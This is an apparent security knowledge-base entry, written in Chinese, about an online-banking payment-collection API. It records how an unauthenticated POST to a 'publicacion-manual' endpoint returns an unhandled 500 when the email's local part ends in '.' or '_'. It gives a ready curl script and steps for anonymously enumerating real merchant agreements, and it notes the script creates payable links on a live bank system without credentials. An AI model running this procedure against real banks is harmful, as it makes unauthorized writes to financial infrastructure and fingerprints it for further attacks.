# OBE 收款 BFF publicacion-manual：mailDeudor 末位点/下划线触发未处理异常 500

> 本条是 kb#1295（同端点匿名写入实证，HTTP 201 + 可支付链接）的**输入校验面补充**。
> 不新增写入影响，只记录一个有稳定正负控的 500 判据，供端点指纹与后续同族审计复用。
> 真实 convenio / identificador / 链接 token 均已脱敏。

## 0. 目标形态

- 企业网银 SPA：`https://<OBE_HOST>/obe/`
- 模块 BFF：`/obe/modulos/cobros/recaudaciones/api/v1.0/`
- 写端点：`POST /obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual`
- 后端 .NET（FluentValidation 风格错误体），统一错误信封
  `{estado, codigo, tipo, detalle, errores[{codigo, titulo, detalle}]}`

## 1. 前置

1. 目标为 OBE 形态企业网银，443 可达，零账号 / 零 Cookie / 零 Authorization
2. 本机有系统代理或 fake-ip 时必须 `curl --noproxy '*'`（Python `requests.Session().trust_env=False`）
3. 需要一个匿名可枚举的真实商户 convenio：
   `GET .../api/v1.0/parametrias/convenios` → `[{"numero": <11位CUIT>, "descripcion": "<商户名>"}]`
4. 请求间隔 ≥3s；写面只造 `importe=0.01`，保留 identificador 便于事后清理

## 2. 请求体模板

```json
{
  "numeroConvenio": <CONVENIO>,
  "tipoDocumentoDeudor": 1,
  "numeroDocumentoDeudor": "20123456",
  "paisDocumentoDeudor": 80,
  "nombreDeudor": "Estimado cliente",
  "mailDeudor": "<被测邮箱>",
  "numeroCelular": "1100000000",
  "importe": 0.01,
  "fechaVencimiento": "2026-12-31",
  "descripcion": "probe"
}
```

除 `mailDeudor` 外全部字段固定，只改这一个变量，构成最小差分。

## 3. 正负控（实测记录）

| mailDeudor | 预期 | 实测 |
|---|---|---|
| `zzprobe_@gmail.com` | 500 | 500 未处理技术异常 |
| `thian_@hotmail.com.ar` | 500 | 500 未处理技术异常 |
| `thian.@hotmail.com.ar` | 500 | 500 未处理技术异常 |
| `thianx@hotmail.com.ar` | 201 | 201 `identificador=<REDACTED>` |
| `zzprobe_a@hotmail.com` | 201 | 201 `identificador=<REDACTED>` |

结论：**判据落在 local part 末位字符是 `.` 或 `_`，与域名（gmail / hotmail）无关**。
三次同构复现稳定，非抖动。

命中回显（500）：

```http
HTTP/1.1 500
Content-Type: application/json
```
```json
{
  "estado": "InternalServerError",
  "codigo": "500",
  "tipo": "technical",
  "detalle": "se ha producido un error inesperado",
  "errores": [{ "codigo": "00001", "titulo": "Error técnico genérico", "detalle": "..." }]
}
```

对照回显（201）：

```http
HTTP/1.1 201 Created
```
```json
{"identificador": <REDACTED_ID>, "linkPago": "https://recaudaciones.<bank>/pago/publicacion?token=<REDACTED>"}
```

## 4. 复现脚本（最小）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual'
CONVENIO='<匿名枚举所得的真实 convenio>'

body() {
  printf '{"numeroConvenio":%s,"tipoDocumentoDeudor":1,"numeroDocumentoDeudor":"20123456","paisDocumentoDeudor":80,"nombreDeudor":"Estimado cliente","mailDeudor":"%s","numeroCelular":"1100000000","importe":0.01,"fechaVencimiento":"2026-12-31","descripcion":"probe"}' "$CONVENIO" "$1"
}

post() {
  curl -sS --noproxy '*' -o /tmp/r.$$ -w '%{http_code}\n' -X POST \
    -H 'Content-Type: application/json' -H 'Accept: application/json' -A "$UA" \
    --data "$(body "$1")" "$BASE"
  head -c 300 /tmp/r.$$; echo; rm -f /tmp/r.$$
}

# 阳性（预期 500）
post 'zzprobe_@gmail.com'
sleep 3
post 'zzprobe.@hotmail.com'
sleep 3
# 阴性对照（预期 201）
post 'zzprobe_a@hotmail.com'
sleep 3
post 'zzprobex@hotmail.com'
```

## 5. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 400 `El número de convenio es obligatorio` | convenio 为空/不存在于 parametrics | 先匿名 GET parametrias/convenios |
| 500 且 `detalle` 为 `ApiRestException: Bad Request` | convenio 不存在或上游拒绝，**不是本缺陷** | 本缺陷的 detalle 必为 `se ha producido un error inesperado` + `codigo 00001` |
| 200 且 body 为 HTML | 本机代理 / SPA fallback | 加 `--noproxy '*'`，核对 content-type |
| 全 201 | 未改到 local part 末位（改到了域名，或字符在中间） | 把 `_`/`.` 放在 `@` 前一位 |
| 429 / 连接重置 | 频率过高 | 间隔 ≥4s |

## 6. 影响评价

- low：无堆栈、无内部路径回显，无持续性 DoS；
- 价值：(a) 端点行为指纹 + 「邮箱语义化处理但未捕获异常」的服务端实现线索；
  (b) 批量发布时的坑：末位带 `.`/`_` 的邮箱会被静默打成 500，别误判为限流/封禁；
- 无新增写入面，写入影响见 kb#1295 / kb#1284。